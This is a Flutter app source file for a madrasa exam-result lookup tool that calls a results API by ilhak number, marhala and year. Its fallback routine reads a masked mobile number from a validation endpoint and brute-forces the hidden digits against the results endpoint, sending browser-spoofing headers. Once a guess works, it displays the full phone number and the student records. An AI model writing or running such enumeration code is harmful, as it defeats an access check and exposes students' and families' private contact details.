import 'dart:convert';
import 'package:flutter/material.dart';
import 'package:http/http.dart' as http;
import 'package:shared_preferences/shared_preferences.dart';

void main() => runApp(const WifaqApp());

const String apiBase = 'https://api.wifaqresult.com';

// Marhala name -> class number (1-based position in the official site dropdown).
const Map<String, int> kMarhalas = {
  'তাকমীল': 1,
  'ফযীলত': 2,
  'সানাবিয়া উলিয়া': 3,
  'সানাবিয়া': 4,
  'মুতাওয়াসসিতা': 5,
  'ইবতিদাইয়া': 6,
  'তাহফিজুল কুরআন': 7,
  'ইলমুত তাজবীদ ওয়াল কিরাআত': 8,
};

// Browser-like headers; some hosts reject the default Dart user agent.
const Map<String, String> kHeaders = {
  'User-Agent':
      'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/120.0 Safari/537.36',
  'Accept': 'application/json',
};

List<int> get kYears {
  final now = DateTime.now().year;
  return [for (int y = now + 1; y >= 2019; y--) y];
}

class WifaqApp extends StatelessWidget {
  const WifaqApp({super.key});

  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Madrasha Result Finder',
      debugShowCheckedModeBanner: false,
      theme: ThemeData(
          colorSchemeSeed: Colors.teal,
          useMaterial3: true,
          brightness: Brightness.light),
      darkTheme: ThemeData(
          colorSchemeSeed: Colors.teal,
          useMaterial3: true,
          brightness: Brightness.dark),
      home: const FinderPage(),
    );
  }
}

class FinderPage extends StatefulWidget {
  const FinderPage({super.key});

  @override
  State<FinderPage> createState() => _FinderPageState();
}

class _FinderPageState extends State<FinderPage> {
  static const _prefsKey = 'ilhak_history';

  TextEditingController? _ilhak; // owned by the Autocomplete field
  int _year = DateTime.now().year;
  String _marhala = 'ইবতিদাইয়া';
  List<String> _history = [];

  bool _running = false;
  bool _cancel = false;
  double _progress = 0;
  String _status = '';
  String _result = '';
  Color _resultColor = Colors.grey;

  @override
  void initState() {
    super.initState();
    _loadHistory();
  }

  String get _ilhakText => _ilhak?.text.trim() ?? '';

  Future<void> _loadHistory() async {
    final p = await SharedPreferences.getInstance();
    setState(() => _history = p.getStringList(_prefsKey) ?? []);
  }

  Future<void> _remember(String ilhak) async {
    ilhak = ilhak.trim();
    if (ilhak.isEmpty) return;
    final p = await SharedPreferences.getInstance();
    final list = p.getStringList(_prefsKey) ?? [];
    list.remove(ilhak);
    list.insert(0, ilhak);
    while (list.length > 20) {
      list.removeLast();
    }
    await p.setStringList(_prefsKey, list);
    setState(() => _history = list);
  }

  // ---- API helpers ----
  bool _hasData(dynamic body) {
    if (body is! Map) return false;
    final data = body['data'];
    if (data == null) return false;
    if (data is List) return data.isNotEmpty;
    if (data is String) return data.trim().isNotEmpty;
    if (data is Map) return data.isNotEmpty;
    return true;
  }

  Future<dynamic> _getJson(Uri url) async {
    try {
      final r =
          await http.get(url, headers: kHeaders).timeout(const Duration(seconds: 25));
      if (r.statusCode < 200 || r.statusCode >= 300) return null;
      return jsonDecode(r.body);
    } catch (_) {
      return null;
    }
  }

  Future<dynamic> _result_(String ilhak, int cls, int year, {String? mobile}) {
    final q = {
      'melhaq': ilhak,
      'class': '$cls',
      'years': '$year',
      if (mobile != null) 'mobile': mobile,
    };
    return _getJson(
        Uri.parse('$apiBase/madrasha-result').replace(queryParameters: q));
  }

  Future<dynamic> _validation(String ilhak, int cls, int year) {
    final q = {'melhaq': ilhak, 'class': '$cls', 'years': '$year'};
    return _getJson(
        Uri.parse('$apiBase/madrasha-validation').replace(queryParameters: q));
  }

  Future<void> _run() async {
    final ilhak = _ilhakText;
    if (ilhak.isEmpty) {
      _finish('Enter the ilhak number first.', Colors.orange);
      return;
    }
    final cls = kMarhalas[_marhala]!;

    setState(() {
      _running = true;
      _cancel = false;
      _progress = 0;
      _result = '';
      _status = 'Fetching result...';
    });

    try {
      // 1) Try the result directly (works without a mobile for open years).
      final direct = await _result_(ilhak, cls, _year);
      if (_hasData(direct)) {
        await _remember(ilhak);
        _finish('SUCCESS\n\n${_summary(direct)}', Colors.green);
        return;
      }

      // 2) Fall back to validation + brute-forcing the masked mobile.
      _log('No direct result. Checking validation...');
      final validation = await _validation(ilhak, cls, _year);
      if (validation == null) {
        _finish('Could not reach the server. Check your connection.',
            Colors.red);
        return;
      }

      final text = jsonEncode(validation);
      final m = RegExp(r'([0-9]{6,})(X+)').firstMatch(text);
      if (m == null) {
        _finish('No result found for this ilhak / marhala / year.', Colors.red);
        return;
      }

      final prefix = m.group(1)!;
      final maskLen = m.group(2)!.length;
      final maxN = _pow10(maskLen) - 1;
      _log('Prefix $prefix${'X' * maskLen}. Trying 0 - $maxN ...');

      for (int i = 0; i <= maxN; i++) {
        if (_cancel) {
          _finish('Cancelled.', Colors.orange);
          return;
        }
        final suffix = i.toString().padLeft(maskLen, '0');
        final mobile = '$prefix$suffix';
        setState(() {
          _progress = (i + 1) / (maxN + 1);
          _status = 'Trying $mobile ...';
        });

        final resp = await _result_(ilhak, cls, _year, mobile: mobile);
        if (_hasData(resp)) {
          await _remember(ilhak);
          _finish(
              'SUCCESS\n\nFull mobile: $mobile  (last $maskLen: $suffix)\n\n${_summary(resp)}',
              Colors.green);
          return;
        }
      }
      _finish('No matching mobile found after all combinations.', Colors.red);
    } finally {
      if (mounted && _running) setState(() => _running = false);
    }
  }

  int _pow10(int n) {
    var r = 1;
    for (var i = 0; i < n; i++) {
      r *= 10;
    }
    return r;
  }

  // Compact, readable summary of the result payload.
  String _summary(dynamic body) {
    try {
      final data = body['data'];
      if (data is List && data.isNotEmpty) {
        final first = data.first;
        final buf = StringBuffer();
        if (first is Map) {
          final name = first['madrasha_bn'] ?? first['madrasha'];
          if (name != null && '$name'.trim().isNotEmpty) {
            buf.writeln('Madrasha: $name');
          }
          // Show the marhala/year the API actually returned (self-verifying),
          // falling back to the selection if the field is absent.
          final apiMarhala = first['class'] ?? _marhala;
          final apiYear = first['years'] ?? _year;
          buf.writeln('Marhala: $apiMarhala  (you sent $_marhala)');
          buf.writeln('Year: $apiYear   Students: ${data.length}');
          // The result already carries the full mobile number.
          final mobiles = <String>{
            for (final d in data)
              if (d is Map && d['mobile'] != null && '${d['mobile']}'.isNotEmpty)
                '${d['mobile']}'
          };
          if (mobiles.isNotEmpty) buf.writeln('Mobile: ${mobiles.join(', ')}');
        }
        buf.writeln('\n${const JsonEncoder.withIndent('  ').convert(data)}');
        return buf.toString();
      }
      return const JsonEncoder.withIndent('  ').convert(body);
    } catch (_) {
      return body.toString();
    }
  }

  void _log(String s) => setState(() => _status = s);

  void _finish(String msg, Color color) {
    if (!mounted) return;
    setState(() {
      _running = false;
      _status = '';
      _result = msg;
      _resultColor = color;
    });
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      appBar: AppBar(
          title: const Text('Madrasha Result Finder'), centerTitle: true),
      body: Center(
        child: ConstrainedBox(
          constraints: const BoxConstraints(maxWidth: 560),
          child: ListView(
            padding: const EdgeInsets.all(20),
            children: [
              // Year
              DropdownButtonFormField<int>(
                value: _year,
                decoration: const InputDecoration(
                    labelText: 'Year (শিক্ষাবর্ষ)',
                    border: OutlineInputBorder()),
                items: [
                  for (final y in kYears)
                    DropdownMenuItem(value: y, child: Text('$y'))
                ],
                onChanged:
                    _running ? null : (v) => setState(() => _year = v ?? _year),
              ),
              const SizedBox(height: 12),

              // Marhala (name -> class)
              DropdownButtonFormField<String>(
                value: _marhala,
                decoration: const InputDecoration(
                    labelText: 'Marhala (মারহালা)',
                    border: OutlineInputBorder()),
                items: [
                  for (final name in kMarhalas.keys)
                    DropdownMenuItem(value: name, child: Text(name))
                ],
                onChanged: _running
                    ? null
                    : (v) => setState(() => _marhala = v ?? _marhala),
              ),
              const SizedBox(height: 12),

              // Ilhak with saved-history suggestions
              Autocomplete<String>(
                optionsBuilder: (v) {
                  final q = v.text.trim().toLowerCase();
                  if (q.isEmpty) return _history;
                  return _history.where((h) => h.toLowerCase().contains(q));
                },
                fieldViewBuilder: (context, controller, focus, onSubmit) {
                  _ilhak = controller; // single source of truth
                  return TextField(
                    controller: controller,
                    focusNode: focus,
                    decoration: const InputDecoration(
                      labelText: 'Ilhak number (ইলহাক নম্বর)',
                      hintText: 'e.g. g-1/1473',
                      helperText: 'Use g instead of ম for girls\' madrasha',
                      border: OutlineInputBorder(),
                      prefixIcon: Icon(Icons.history),
                    ),
                  );
                },
              ),
              const SizedBox(height: 20),

              Row(
                children: [
                  Expanded(
                    child: FilledButton.icon(
                      onPressed: _running ? null : _run,
                      icon: const Icon(Icons.search),
                      label: const Text('Find Result'),
                    ),
                  ),
                  if (_running) ...[
                    const SizedBox(width: 12),
                    OutlinedButton(
                      onPressed: () => setState(() => _cancel = true),
                      child: const Text('Cancel'),
                    ),
                  ],
                ],
              ),
              const SizedBox(height: 20),

              if (_running) ...[
                LinearProgressIndicator(
                    value: _progress == 0 ? null : _progress),
                const SizedBox(height: 8),
                Text(_status, style: Theme.of(context).textTheme.bodySmall),
              ],
              if (_result.isNotEmpty)
                Card(
                  color: _resultColor.withValues(alpha: 0.12),
                  child: Padding(
                    padding: const EdgeInsets.all(14),
                    child: SelectableText(
                      _result,
                      style: TextStyle(
                          fontFamily: 'monospace', color: _resultColor),
                    ),
                  ),
                ),
            ],
          ),
        ),
      ),
    );
  }
}
